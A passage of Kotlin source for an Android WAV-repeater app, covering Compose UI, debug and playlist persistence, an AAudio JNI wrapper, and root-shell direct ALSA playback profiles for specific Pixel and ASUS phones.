                " · unprocessed support not reported"
            } else {
                ""
            }
            "Recording: ${File(state.filePath).name}$supportNote"
        }
        is RecordingUiState.Completed -> {
            val seconds = state.durationMillis / 1_000.0
            val supportNote = if (state.platformReportsUnprocessedSupport == false) {
                " · unprocessed support not reported"
            } else {
                ""
            }
            "Saved: ${File(state.filePath).name} · " +
                "${String.format(Locale.US, "%.1f", seconds)} s$supportNote"
        }
        is RecordingUiState.Failed -> "Recording failed: ${state.message}"
    }
    Text(
        text = text,
        style = MaterialTheme.typography.bodySmall,
        color = if (state is RecordingUiState.Failed) {
            MaterialTheme.colorScheme.error
        } else {
            MaterialTheme.colorScheme.onSurfaceVariant
        },
        maxLines = 2,
        overflow = TextOverflow.Ellipsis
    )
}

@Composable
private fun EmptyListSurface(modifier: Modifier = Modifier) {
    Surface(
        modifier = modifier.fillMaxWidth(),
        shape = RoundedCornerShape(8.dp),
        tonalElevation = 1.dp,
        color = MaterialTheme.colorScheme.surfaceContainer
    ) {
        Box(
            modifier = Modifier.fillMaxSize(),
            contentAlignment = Alignment.Center
        ) {
            Text(
                text = "No WAV files",
                style = MaterialTheme.typography.bodyLarge,
                color = MaterialTheme.colorScheme.onSurfaceVariant
            )
        }
    }
}

@Composable
private fun WavItemRow(
    index: Int,
    item: WavAudioItem,
    isCurrent: Boolean,
    enabled: Boolean,
    onRepeatChange: (String) -> Unit,
    onPlaybackEnabledChange: (Boolean) -> Unit,
    onDelete: () -> Unit
) {
    val colors = if (isCurrent) {
        CardDefaults.cardColors(
            containerColor = MaterialTheme.colorScheme.primaryContainer,
            contentColor = MaterialTheme.colorScheme.onPrimaryContainer
        )
    } else {
        CardDefaults.cardColors(
            containerColor = MaterialTheme.colorScheme.surfaceContainer,
            contentColor = MaterialTheme.colorScheme.onSurface
        )
    }

    Card(
        modifier = Modifier.fillMaxWidth(),
        shape = RoundedCornerShape(8.dp),
        colors = colors
    ) {
        Row(
            modifier = Modifier
                .fillMaxWidth()
                .padding(horizontal = 8.dp, vertical = 5.dp),
            horizontalArrangement = Arrangement.spacedBy(6.dp),
            verticalAlignment = Alignment.CenterVertically
        ) {
            Checkbox(
                checked = item.isPlaybackEnabled,
                onCheckedChange = onPlaybackEnabledChange,
                enabled = enabled,
                modifier = Modifier.size(36.dp)
            )

            Icon(
                imageVector = Icons.Default.MusicNote,
                contentDescription = null,
                modifier = Modifier.size(20.dp)
            )

            Column(modifier = Modifier.weight(1f)) {
                Text(
                    text = "${index + 1}. ${item.displayName}",
                    maxLines = 2,
                    overflow = TextOverflow.Ellipsis,
                    style = MaterialTheme.typography.bodyLarge
                )
            }

            RepeatTextField(
                value = item.repeatText,
                onValueChange = onRepeatChange,
                label = "Repeats",
                modifier = Modifier.width(82.dp),
                enabled = enabled && item.isPlaybackEnabled
            )

            IconButton(
                onClick = onDelete,
                enabled = enabled,
                modifier = Modifier.size(40.dp)
            ) {
                Icon(
                    imageVector = Icons.Default.Delete,
                    contentDescription = "Delete"
                )
            }
        }
    }
}

private data class WavAudioItem(
    val uri: String,
    val localPath: String,
    val displayName: String,
    val repeatText: String,
    val isPlaybackEnabled: Boolean = true,
    val deleteLocalFileOnRemove: Boolean = true,
    val id: String = UUID.randomUUID().toString()
)

private data class QueueItem(
    val sourceUri: String,
    val localPath: String,
    val displayName: String,
    val repeatCount: Int
)

private data class QueuePlaybackRequest(
    val items: List<QueueItem>,
    val sameFileDelayMillis: Long,
    val differentFileDelayMillis: Long,
    val useAaudioExclusive: Boolean,
    val useDirectAlsa: Boolean,
    val useDirectAlsaInitHijack: Boolean,
    val useLowLatencyAudioTrack: Boolean,
    val forceStereoRouteAssist: Boolean,
    val directAlsaPcmDevice: Int?,
    val recordUnprocessed: Boolean,
    val processing: PlaybackProcessing = PlaybackProcessing()
)

private data class ImportResult(
    val items: List<WavAudioItem>,
    val skippedCount: Int
)

internal data class DebugAudioConfig(
    val localPaths: List<String>,
    val repeatCount: Int,
    val sameFileDelaySeconds: String,
    val differentFileDelaySeconds: String,
    val useAaudioExclusive: Boolean,
    val useDirectAlsa: Boolean,
    val useDirectAlsaInitHijack: Boolean,
    val useLowLatencyAudioTrack: Boolean,
    val forceStereoRouteAssist: Boolean,
    val directAlsaPcmDevice: Int?,
    val recordUnprocessed: Boolean,
    val autoPlayOnLoad: Boolean,
    val processing: PlaybackProcessing = PlaybackProcessing()
) {
    companion object {
        fun from(intent: Intent, debugBuild: Boolean = BuildConfig.DEBUG): DebugAudioConfig? {
            if (!debugBuild) return null
            val paths = intent.debugAudioPaths()
                ?: return null
            val repeatCount = intent.getIntExtra(DEBUG_REPEAT_COUNT_EXTRA, 10).coerceAtLeast(1)
            return DebugAudioConfig(
                localPaths = paths,
                repeatCount = repeatCount,
                sameFileDelaySeconds = intent.getStringExtra(DEBUG_SAME_DELAY_EXTRA) ?: "0",
                differentFileDelaySeconds = intent.getStringExtra(DEBUG_DIFFERENT_DELAY_EXTRA) ?: "0",
                useAaudioExclusive = intent.getBooleanExtra(DEBUG_AAUDIO_EXCLUSIVE_EXTRA, false),
                useDirectAlsa = intent.getBooleanExtra(DEBUG_DIRECT_ALSA_EXTRA, false),
                useDirectAlsaInitHijack =
                    intent.getBooleanExtra(DEBUG_DIRECT_ALSA_INIT_HIJACK_EXTRA, false),
                useLowLatencyAudioTrack =
                    intent.getBooleanExtra(DEBUG_LOW_LATENCY_AUDIOTRACK_EXTRA, false),
                forceStereoRouteAssist =
                    intent.getBooleanExtra(DEBUG_FORCE_STEREO_ROUTE_ASSIST_EXTRA, false),
                directAlsaPcmDevice = if (intent.hasExtra(DEBUG_DIRECT_ALSA_PCM_DEVICE_EXTRA)) {
                    intent.getIntExtra(DEBUG_DIRECT_ALSA_PCM_DEVICE_EXTRA, -1)
                        .takeIf { device -> device >= 0 }
                } else {
                    null
                },
                recordUnprocessed =
                    intent.getBooleanExtra(DEBUG_RECORD_UNPROCESSED_EXTRA, false),
                autoPlayOnLoad = true,
                processing = parseDebugProcessing(intent.getStringExtra("debugPlaybackProcessing"))
            )
        }
    }
}

internal fun Context.savePersistedDebugAudioConfig(config: DebugAudioConfig) {
    getSharedPreferences(PERSISTED_PLAYLIST_PREFERENCES, Context.MODE_PRIVATE)
        .edit()
        .putString(PERSISTED_PLAYLIST_PATHS, config.localPaths.joinToString("\n"))
        .putInt(PERSISTED_PLAYLIST_REPEAT_COUNT, config.repeatCount)
        .putString(PERSISTED_PLAYLIST_SAME_DELAY, config.sameFileDelaySeconds)
        .putString(PERSISTED_PLAYLIST_DIFFERENT_DELAY, config.differentFileDelaySeconds)
        .putBoolean(PERSISTED_PLAYLIST_AAUDIO, config.useAaudioExclusive)
        .putBoolean(PERSISTED_PLAYLIST_DIRECT_ALSA, config.useDirectAlsa)
        .putBoolean(PERSISTED_PLAYLIST_INIT_HIJACK, config.useDirectAlsaInitHijack)
        .putBoolean(PERSISTED_PLAYLIST_LOW_LATENCY, config.useLowLatencyAudioTrack)
        .putBoolean(PERSISTED_PLAYLIST_ROUTE_ASSIST, config.forceStereoRouteAssist)
        .putInt(PERSISTED_PLAYLIST_PCM_DEVICE, config.directAlsaPcmDevice ?: -1)
        .putBoolean(PERSISTED_PLAYLIST_RECORD_UNPROCESSED, config.recordUnprocessed)
        .putString("processing", debugProcessingJson(config.processing).toString())
        .apply()
}

internal fun Context.loadPersistedDebugAudioConfig(): DebugAudioConfig? {
    val preferences =
        getSharedPreferences(PERSISTED_PLAYLIST_PREFERENCES, Context.MODE_PRIVATE)
    val paths = preferences.getString(PERSISTED_PLAYLIST_PATHS, null)
        ?.lineSequence()
        ?.filter { path -> path.isNotBlank() }
        ?.toList()
        .orEmpty()
    if (paths.isEmpty()) return null

    return DebugAudioConfig(
        localPaths = paths,
        repeatCount = preferences.getInt(PERSISTED_PLAYLIST_REPEAT_COUNT, 1).coerceAtLeast(1),
        sameFileDelaySeconds = preferences.getString(PERSISTED_PLAYLIST_SAME_DELAY, "0.8")
            ?: "0.8",
        differentFileDelaySeconds =
            preferences.getString(PERSISTED_PLAYLIST_DIFFERENT_DELAY, "0") ?: "0",
        useAaudioExclusive = preferences.getBoolean(PERSISTED_PLAYLIST_AAUDIO, false),
        useDirectAlsa = preferences.getBoolean(PERSISTED_PLAYLIST_DIRECT_ALSA, false),
        useDirectAlsaInitHijack =
            preferences.getBoolean(PERSISTED_PLAYLIST_INIT_HIJACK, false),
        useLowLatencyAudioTrack =
            preferences.getBoolean(PERSISTED_PLAYLIST_LOW_LATENCY, false),
        forceStereoRouteAssist =
            preferences.getBoolean(PERSISTED_PLAYLIST_ROUTE_ASSIST, false),
        directAlsaPcmDevice = preferences.getInt(PERSISTED_PLAYLIST_PCM_DEVICE, -1)
            .takeIf { device -> device >= 0 },
        recordUnprocessed =
            preferences.getBoolean(PERSISTED_PLAYLIST_RECORD_UNPROCESSED, false),
        autoPlayOnLoad = false,
        processing = parseDebugProcessing(preferences.getString("processing", null))
    )
}

private fun Context.isPersistedPlaybackEnabled(localPath: String): Boolean {
    val disabledPaths =
        getSharedPreferences(PERSISTED_PLAYLIST_PREFERENCES, Context.MODE_PRIVATE)
            .getStringSet(PERSISTED_PLAYLIST_DISABLED_PATHS, emptySet())
            .orEmpty()
    return localPath !in disabledPaths
}

private fun Context.setPersistedPlaybackEnabled(localPath: String, enabled: Boolean) {
    val preferences =
        getSharedPreferences(PERSISTED_PLAYLIST_PREFERENCES, Context.MODE_PRIVATE)
    val disabledPaths =
        preferences.getStringSet(PERSISTED_PLAYLIST_DISABLED_PATHS, emptySet())
            .orEmpty()
            .toMutableSet()
    if (enabled) {
        disabledPaths.remove(localPath)
    } else {
        disabledPaths.add(localPath)
    }
    preferences.edit()
        .putStringSet(PERSISTED_PLAYLIST_DISABLED_PATHS, disabledPaths)
        .apply()
}

private fun selectedPlaybackPathStatus(
    useDirectAlsa: Boolean,
    useAaudioExclusive: Boolean,
    useDirectAlsaInitHijack: Boolean = false
): String {
    return when {
        useDirectAlsa -> if (usesPixel10Mmap(Build.DEVICE, Build.VERSION.SDK_INT)) {
            "Selected: Direct ALSA (root / mmap + NOIRQ)"
        } else {
            "Selected: Direct ALSA (root / TinyALSA pcm_write)"
        }
        useDirectAlsaInitHijack -> "Selected: Direct ALSA (init-hijack)"
        useAaudioExclusive -> "Selected: AAudio EXCLUSIVE"
        else -> "Selected: AudioTrack"
    }
}

private fun Context.fallbackDebugAudioFiles(): List<File> {
    val roots = listOf(
        File(filesDir, "debug-audio")
    )
    for (root in roots) {
        if (!root.isDirectory) continue
        val files = root.walkTopDown()
            .filter { file -> file.isFile && file.extension.equals("wav", ignoreCase = true) }
            .sortedBy { file -> file.name }
            .toList()
        if (files.isNotEmpty()) return files
    }
    return emptyList()
}

private data class WavPcmSpec(
    val sampleRate: Int,
    val channelMask: Int,
    val channelCount: Int,
    val audioFormat: Int,
    val bitsPerSample: Int,
    val encoding: Int,
    val frameSize: Int,
    val averageBytesPerSecond: Int,
    val dataOffset: Long,
    val dataSize: Long
)

private data class WavFormatChunk(
    val audioFormat: Int,
    val channelCount: Int,
    val sampleRate: Int,
    val averageBytesPerSecond: Int,
    val blockAlign: Int,
    val bitsPerSample: Int,
    val channelMask: Int?
)

private sealed interface PlaybackUiState {
    data object Idle : PlaybackUiState

    data class Playing(
        val currentUri: String,
        val currentDisplayName: String,
        val currentRepeat: Int,
        val totalRepeats: Int
    ) : PlaybackUiState

    data class Waiting(
        val currentUri: String,
        val currentDisplayName: String,
        val nextRepeat: Int,
        val totalRepeats: Int
    ) : PlaybackUiState
}

private sealed interface RecordingUiState {
    data object Idle : RecordingUiState

    data class Recording(
        val filePath: String,
        val platformReportsUnprocessedSupport: Boolean?
    ) : RecordingUiState

    data class Completed(
        val filePath: String,
        val dataBytes: Long,
        val durationMillis: Long,
        val platformReportsUnprocessedSupport: Boolean?
    ) : RecordingUiState

    data class Failed(val message: String) : RecordingUiState
}

internal fun debugAaudioCapability(): org.json.JSONObject = runCatching {
    val stream = NativeAaudioStream.open(48000, 1)
    try {
        org.json.JSONObject().put("available", true).put("sample_rate", stream.info.sampleRate)
            .put("sharing", stream.info.sharingModeLabel)
    } finally { stream.close() }
}.getOrElse { org.json.JSONObject().put("available", false).put("reason", it.message) }

private data class AaudioStreamInfo(
    val sharingMode: Int,
    val performanceMode: Int,
    val sampleRate: Int,
    val channelCount: Int,
    val framesPerBurst: Int,
    val bufferCapacityFrames: Int,
    val bufferSizeFrames: Int
) {
    val sharingModeLabel: String
        get() = when (sharingMode) {
            0 -> "EXCLUSIVE"
            1 -> "SHARED"
            else -> sharingMode.toString()
        }

    val performanceModeLabel: String
        get() = when (performanceMode) {
            10 -> "NONE"
            11 -> "POWER_SAVING"
            12 -> "LOW_LATENCY"
            else -> performanceMode.toString()
        }
}

private class NativeAaudioStream private constructor() {
    @Volatile
    private var nativeHandle = 0L

    lateinit var info: AaudioStreamInfo
        private set

    private fun openInternal(sampleRate: Int, channelCount: Int) {
        nativeHandle = nativeOpen(sampleRate, channelCount)
        try {
            val values = nativeGetInfo(requireHandle())
            check(values.size >= AAUDIO_INFO_VALUE_COUNT) {
                "AAudio stream info is incomplete"
            }
            info = AaudioStreamInfo(
                sharingMode = values[0],
                performanceMode = values[1],
                sampleRate = values[2],
                channelCount = values[3],
                framesPerBurst = values[4],
                bufferCapacityFrames = values[5],
                bufferSizeFrames = values[6]
            )
        } catch (exception: Throwable) {
            close()
            throw exception
        }
    }

    fun start() {
        nativeStart(requireHandle())
    }

    fun write(
        buffer: ByteArray,
        offset: Int,
        byteCount: Int,
        timeoutNanos: Long = AAUDIO_WRITE_TIMEOUT_NANOS
    ): Int {
        return nativeWrite(requireHandle(), buffer, offset, byteCount, timeoutNanos)
    }

    fun framesRead(): Long {
        return nativeGetFramesRead(requireHandle())
    }

    fun xRunCount(): Int {
        return nativeGetXRunCount(requireHandle())
    }

    @Synchronized
    fun requestStop() {
        val handle = nativeHandle
        if (handle != 0L) {
            nativeRequestStop(handle)
        }
    }

    @Synchronized
    fun close() {
        val handle = nativeHandle
        if (handle == 0L) return
        nativeHandle = 0L
        nativeClose(handle)
    }

    private fun requireHandle(): Long {
        return nativeHandle.takeIf { it != 0L }
            ?: error("AAudio stream is closed")
    }

    private external fun nativeOpen(sampleRate: Int, channelCount: Int): Long
    private external fun nativeGetInfo(handle: Long): IntArray
    private external fun nativeStart(handle: Long)
    private external fun nativeWrite(
        handle: Long,
        buffer: ByteArray,
        offset: Int,
        byteCount: Int,
        timeoutNanos: Long
    ): Int
    private external fun nativeGetFramesRead(handle: Long): Long
    private external fun nativeGetXRunCount(handle: Long): Int
    private external fun nativeRequestStop(handle: Long)
    private external fun nativeClose(handle: Long)

    companion object {
        init {
            System.loadLibrary("audiorepeater_native")
        }

        fun open(sampleRate: Int, channelCount: Int): NativeAaudioStream {
            return NativeAaudioStream().apply {
                openInternal(sampleRate, channelCount)
            }
        }

        private const val AAUDIO_INFO_VALUE_COUNT = 7
        private const val AAUDIO_WRITE_TIMEOUT_NANOS = 1_000_000_000L
    }
}

internal data class RootAlsaProfile(
    val label: String,
    val expectedDevice: String,
    val card: Int,
    val pcmDevice: Int,
    val pcmNode: String,
    val periodSize: Int,
    val periodCount: Int,
    val tinymixPath: String,
    val routeQueryCommand: String,
    val routeEnableCommand: String,
    val routeDisableCommand: String,
    val usesMmap: Boolean = false,
    val helperPath: String = ROOT_ALSA_TINYPLAY_PATH,
    val helperSha256: String = ROOT_ALSA_TINYPLAY_SHA256,
    val pcmOpenRetryCount: Int = 0
) {
    val apiLabel: String get() = if (usesMmap) "pcm_mmap_write" else "pcm_write"

    fun playbackCommand(wavPath: String): String {
        val helper = shellQuote(helperPath)
        val input = shellQuote(wavPath)
        val expectedHash = shellQuote(helperSha256)
        val playbackArguments = if (usesMmap) {
            "$card $pcmDevice $periodSize $periodCount 7200"
        } else {
            "-D $card -d $pcmDevice -p $periodSize -n $periodCount"
        }
        val expectedDeviceValue = shellQuote(expectedDevice)
        val expectedNodeValue = shellQuote(pcmNode)
        val pcmPidFileValue = shellQuote(pcmPidFile)
        // Enter SCHED_RR before opening PCM. S10's 16 ms write buffer also
        // needs bounded scheduling latency throughout the packet.
        val realtimePlayback = usesMmap || expectedDevice == "beyond1"
        val playbackPrefix = if (realtimePlayback) "chrt -r 10 " else ""
        val schedulingProof = if (realtimePlayback) {
            "echo \"A2M_ALSA_PCM_SCHED ${'$'}(chrt -p \"${'$'}pcm_pid\" 2>&1)\""
        } else ""
        return """
            set -u
            helper=$helper
            input=$input
            expected_hash=$expectedHash
            expected_device=$expectedDeviceValue
            expected_node=$expectedNodeValue
            expected_status=/proc/asound/card${card}/pcm${pcmDevice}p/sub0/status
            pcm_pid_file=$pcmPidFileValue
            helper_output="${'$'}{input}.tinyplay-output"
            pcm_pid=
            pcm_pid_is_ours() {
              target_pid=${'$'}1
              [ -n "${'$'}target_pid" ] || return 1
              target_exe=${'$'}(readlink /proc/"${'$'}target_pid"/exe 2>/dev/null || true)
              target_fds=${'$'}(
                for fd in /proc/"${'$'}target_pid"/fd/*; do
                  readlink "${'$'}fd" 2>/dev/null || true
                done
              )
              case "${'$'}target_exe ${'$'}target_fds" in
                *"${'$'}helper"*|*"${'$'}expected_node"*) return 0 ;;
                *) return 1 ;;
              esac
            }
            terminate_pcm_pid() {
              target_pid=${'$'}1
              pcm_pid_is_ours "${'$'}target_pid" || return 0
              kill "${'$'}target_pid" 2>/dev/null || true
              stop_probe=0
              while kill -0 "${'$'}target_pid" 2>/dev/null && [ "${'$'}stop_probe" -lt 20 ]; do
                stop_probe=${'$'}((stop_probe + 1))
                sleep 0.01
              done
              if kill -0 "${'$'}target_pid" 2>/dev/null; then
                kill -9 "${'$'}target_pid" 2>/dev/null || true
              fi
              wait "${'$'}target_pid" 2>/dev/null || true
              echo "A2M_ALSA_PCM_REAPED pid=${'$'}target_pid node=${'$'}expected_node"
            }
            reap_stale_pcm() {
              tracked_pid=${'$'}(cat "${'$'}pcm_pid_file" 2>/dev/null || true)
              case "${'$'}tracked_pid" in
                ''|*[!0-9]*) ;;
                *) terminate_pcm_pid "${'$'}tracked_pid" ;;
              esac
              owner_pid=${'$'}(
                sed -n 's/.*owner_pid[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' \
                  "${'$'}expected_status" 2>/dev/null | head -n 1
              )
              case "${'$'}owner_pid" in
                ''|*[!0-9]*) ;;
                *)
                  if [ "${'$'}owner_pid" != "${'$'}tracked_pid" ]; then
                    terminate_pcm_pid "${'$'}owner_pid"
                  fi
                  ;;
              esac
              rm -f "${'$'}pcm_pid_file"
            }
            cleanup() {
              terminate_pcm_pid "${'$'}{pcm_pid:-}"
              reap_stale_pcm
              rm -f "${'$'}helper_output"
              $routeDisableCommand >/dev/null 2>&1 || true
              final_route=$($routeQueryCommand 2>&1 || true)
              echo "A2M_ALSA_ROUTE_DISABLED ${'$'}final_route"
            }
            trap cleanup EXIT HUP INT TERM
            actual_device=${'$'}(getprop ro.product.device)
            [ "${'$'}actual_device" = "${'$'}expected_device" ] || {
              echo "A2M_ALSA_DEVICE_MISMATCH actual=${'$'}actual_device expected=${'$'}expected_device"
              exit 20
            }
            [ -x "${'$'}helper" ] || {
              echo "A2M_ALSA_HELPER_MISSING ${'$'}helper"
              exit 21
            }
            actual_hash=${'$'}(sha256sum "${'$'}helper" | cut -d ' ' -f 1)
            [ "${'$'}actual_hash" = "${'$'}expected_hash" ] || {
              echo "A2M_ALSA_HELPER_HASH_MISMATCH actual=${'$'}actual_hash expected=${'$'}expected_hash"
              exit 22
            }
            [ -r "${'$'}input" ] || {
              echo "A2M_ALSA_INPUT_UNREADABLE ${'$'}input"
              exit 23
            }
            reap_stale_pcm
            echo "A2M_ALSA_ROOT ${'$'}(id)"
            echo "A2M_ALSA_PROFILE $label card=$card device=$pcmDevice node=${'$'}expected_node period=$periodSize x $periodCount"
            $routeEnableCommand
            active_route=${'$'}($routeQueryCommand 2>&1)
            echo "A2M_ALSA_ROUTE_ENABLED ${'$'}active_route"
            case "${'$'}active_route" in
              *On*) ;;
              *) echo "A2M_ALSA_ROUTE_ENABLE_FAILED"; exit 24 ;;
            esac
            $playbackPrefix"${'$'}helper" "${'$'}input" $playbackArguments \
              >"${'$'}helper_output" 2>&1 &
            pcm_pid=${'$'}!
            echo "${'$'}pcm_pid" >"${'$'}pcm_pid_file"
            echo "A2M_ALSA_PCM_PID ${'$'}pcm_pid"
            fd_targets=
            pcm_status=
            pcm_live=0
            fd_probe=0
            while [ "${'$'}fd_probe" -lt 20 ]; do
              fd_targets=${'$'}(
                for fd in /proc/"${'$'}pcm_pid"/fd/*; do
                  readlink "${'$'}fd" 2>/dev/null || true
                done
              )
              pcm_status=${'$'}(cat "${'$'}expected_status" 2>/dev/null || true)
              case "${'$'}fd_targets" in
                *"${'$'}expected_node"*) break ;;
              esac
              case "${'$'}pcm_status" in
                *RUNNING*"${'$'}pcm_pid"*) pcm_live=1; break ;;
              esac
              kill -0 "${'$'}pcm_pid" 2>/dev/null || break
              fd_probe=${'$'}((fd_probe + 1))
              sleep 0.005
            done
            echo "A2M_ALSA_PCM_FDS ${'$'}fd_targets"
            echo "A2M_ALSA_PCM_STATUS ${'$'}(echo "${'$'}pcm_status" | tr '\n' ' ')"
            $schedulingProof
            case "${'$'}fd_targets" in
              *"${'$'}expected_node"*)
                echo "A2M_ALSA_PCM_FD_LIVE node=${'$'}expected_node pid=${'$'}pcm_pid"
                ;;
            esac
            if [ "${'$'}pcm_live" -eq 1 ]; then
              echo "A2M_ALSA_PCM_LIVE node=${'$'}expected_node pid=${'$'}pcm_pid"
            fi
            case "${'$'}fd_targets" in
              *"${'$'}expected_node"*) ;;
              *)
                if [ "${'$'}pcm_live" -eq 1 ]; then
                  :
                elif ! kill -0 "${'$'}pcm_pid" 2>/dev/null; then
                  wait "${'$'}pcm_pid"
                  pcm_rc=${'$'}?
                  pcm_pid=
                  rm -f "${'$'}pcm_pid_file"
                  helper_log=${'$'}(cat "${'$'}helper_output" 2>/dev/null || true)
                  rm -f "${'$'}helper_output"
                  [ -z "${'$'}helper_log" ] || printf '%s\n' "${'$'}helper_log"
                  case "${'$'}helper_log" in
                    *"Unable to open PCM"*|*"Error playing sample"*)
                      echo "A2M_ALSA_PCM_FAILED exit=27"
                      exit 27
                      ;;
                  esac
                  [ "${'$'}pcm_rc" -eq 0 ] || {
                    echo "A2M_ALSA_PCM_FAILED exit=${'$'}pcm_rc"
                    exit "${'$'}pcm_rc"
                  }
                  if [ "$usesMmap" = "true" ] &&
                    printf '%s\n' "${'$'}helper_log" | grep -Fq "A2M_ALSA_PCM_FD_LIVE node=${'$'}expected_node" &&
                    printf '%s\n' "${'$'}helper_log" | grep -Fq "A2M_ALSA_MMAP_RENDERED core_frames=" &&
                    printf '%s\n' "${'$'}helper_log" | grep -Fq "A2M_ALSA_MMAP_STOP state=SETUP"; then
                    echo "A2M_ALSA_PCM_COMPLETE node=${'$'}expected_node"
                    exit 0
                  fi
                  echo "A2M_ALSA_PCM_SHORT_COMPLETE requested_node=${'$'}expected_node"
                  exit 26
                else
                  echo "A2M_ALSA_PCM_NODE_MISMATCH expected=${'$'}expected_node"
                  kill "${'$'}pcm_pid" 2>/dev/null || true
                  wait "${'$'}pcm_pid" 2>/dev/null || true
                  exit 25
                fi
                ;;
            esac
            wait "${'$'}pcm_pid"
            pcm_rc=${'$'}?
            pcm_pid=
            rm -f "${'$'}pcm_pid_file"
            helper_log=${'$'}(cat "${'$'}helper_output" 2>/dev/null || true)
            rm -f "${'$'}helper_output"
            [ -z "${'$'}helper_log" ] || printf '%s\n' "${'$'}helper_log"
            case "${'$'}helper_log" in
              *"Unable to open PCM"*|*"Error playing sample"*)
                echo "A2M_ALSA_PCM_FAILED exit=27"
                exit 27
                ;;
            esac
            [ "${'$'}pcm_rc" -eq 0 ] || {
              echo "A2M_ALSA_PCM_FAILED exit=${'$'}pcm_rc"
              exit "${'$'}pcm_rc"
            }
            echo "A2M_ALSA_PCM_COMPLETE node=${'$'}expected_node"
        """.trimIndent()
    }

    fun cleanupCommand(): String {
        val helper = shellQuote(helperPath)
        val expectedNodeValue = shellQuote(pcmNode)
        val pcmPidFileValue = shellQuote(pcmPidFile)
        return """
            helper=$helper
            expected_node=$expectedNodeValue
            expected_status=/proc/asound/card${card}/pcm${pcmDevice}p/sub0/status
            pcm_pid_file=$pcmPidFileValue
            terminate_if_ours() {
              target_pid=${'$'}1
              [ -n "${'$'}target_pid" ] || return 0
              target_exe=${'$'}(readlink /proc/"${'$'}target_pid"/exe 2>/dev/null || true)
              target_fds=${'$'}(
                for fd in /proc/"${'$'}target_pid"/fd/*; do
                  readlink "${'$'}fd" 2>/dev/null || true
                done
              )
              case "${'$'}target_exe ${'$'}target_fds" in
                *"${'$'}helper"*|*"${'$'}expected_node"*) ;;
                *) return 0 ;;
              esac
              kill "${'$'}target_pid" 2>/dev/null || true
              stop_probe=0
              while kill -0 "${'$'}target_pid" 2>/dev/null && [ "${'$'}stop_probe" -lt 20 ]; do
                stop_probe=${'$'}((stop_probe + 1))
                sleep 0.01
              done
              if kill -0 "${'$'}target_pid" 2>/dev/null; then
                kill -9 "${'$'}target_pid" 2>/dev/null || true
              fi
              echo "A2M_ALSA_PCM_REAPED pid=${'$'}target_pid node=${'$'}expected_node"
            }
            tracked_pid=${'$'}(cat "${'$'}pcm_pid_file" 2>/dev/null || true)
            case "${'$'}tracked_pid" in
              ''|*[!0-9]*) ;;
              *) terminate_if_ours "${'$'}tracked_pid" ;;
            esac
            owner_pid=${'$'}(
              sed -n 's/.*owner_pid[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' \
                "${'$'}expected_status" 2>/dev/null | head -n 1
            )
            case "${'$'}owner_pid" in
              ''|*[!0-9]*) ;;
              *)
                if [ "${'$'}owner_pid" != "${'$'}tracked_pid" ]; then
                  terminate_if_ours "${'$'}owner_pid"
                fi
                ;;
            esac
            rm -f "${'$'}pcm_pid_file"
            $routeDisableCommand >/dev/null 2>&1 || true
        """.trimIndent()
    }

    private val pcmPidFile: String
        get() = "$ROOT_ALSA_RUNTIME_DIRECTORY/pcm-card${card}-device${pcmDevice}.pid"

    companion object {
        fun current(requestedPcmDevice: Int? = null): RootAlsaProfile {
            return when (Build.DEVICE) {
                "flame" -> {
                    require(requestedPcmDevice == null || requestedPcmDevice == 13) {
                        "Pixel 4 direct ALSA only supports PCM13"
                    }
                    RootAlsaProfile(
                        label = "Pixel 4 flame MultiMedia5",
                        expectedDevice = "flame",
                        card = 0,
                        pcmDevice = 13,
                        pcmNode = "/dev/snd/pcmC0D13p",
                        periodSize = 1024,
                        periodCount = 2,
                        tinymixPath = "/data/local/tmp/pixel4_alsa/tinymix",
                        routeQueryCommand = "/data/local/tmp/pixel4_alsa/tinymix -D 0 1611",
                        routeEnableCommand = "/data/local/tmp/pixel4_alsa/tinymix -D 0 1611 1 0",
                        routeDisableCommand = "/data/local/tmp/pixel4_alsa/tinymix -D 0 1611 0 0"
                    )
                }
                "ASUS_I005_1" -> {
                    val verifiedFirmware = Build.VERSION.SDK_INT == 30 ||
                        (Build.VERSION.SDK_INT == 33 &&
                            Build.VERSION.INCREMENTAL == "33.0210.0210.200-0" &&
                            Build.TYPE == "user" && Build.TAGS == "release-keys")
                    require(Build.MODEL == "ASUS_I005DA" && verifiedFirmware) {
                        "ROG5s direct ALSA requires ASUS_I005DA Android 11 or Android 13 33.0210.0210.200-0"
                    }
                    require(requestedPcmDevice == null || requestedPcmDevice == 9) {
                        "ROG5s direct ALSA only supports PCM9"
                    }
                    RootAlsaProfile(
                        label = "ROG5s ASUS_I005_1 MultiMedia5",
                        expectedDevice = "ASUS_I005_1",
                        card = 0,
                        pcmDevice = 9,
                        pcmNode = "/dev/snd/pcmC0D9p",
                        periodSize = 256,
                        periodCount = 4,
                        tinymixPath = "/system/bin/tinymix",
                        routeQueryCommand =
                            "/system/bin/tinymix -D 0 'SEN_MI2S_RX Audio Mixer MultiMedia5'",
                        routeEnableCommand =
                            "/system/bin/tinymix -D 0 'SEN_MI2S_RX Audio Mixer MultiMedia5' 1 0",
                        routeDisableCommand =
                            "/system/bin/tinymix -D 0 'SEN_MI2S_RX Audio Mixer MultiMedia5' 0 0",
                        pcmOpenRetryCount = 4
                    )
                }
                "panther" -> {
                    require(requestedPcmDevice == null || requestedPcmDevice == 1) {
                        "Pixel 7 direct ALSA only supports PCM1"
                    }
                    RootAlsaProfile(
                        label = "Pixel 7 panther EP2",
                        expectedDevice = "panther",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 480,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 get 317",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 set 317 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 set 317 0"
                    )
                }
                "frankel" -> {
                    require(requestedPcmDevice == null || requestedPcmDevice == 1) {
                        "Pixel 10 direct ALSA only supports PCM1"
                    }
                    RootAlsaProfile(
                        label = "Pixel 10 frankel EP2",
                        expectedDevice = "frankel",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 512,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 get 294",
                        routeEnableCommand =
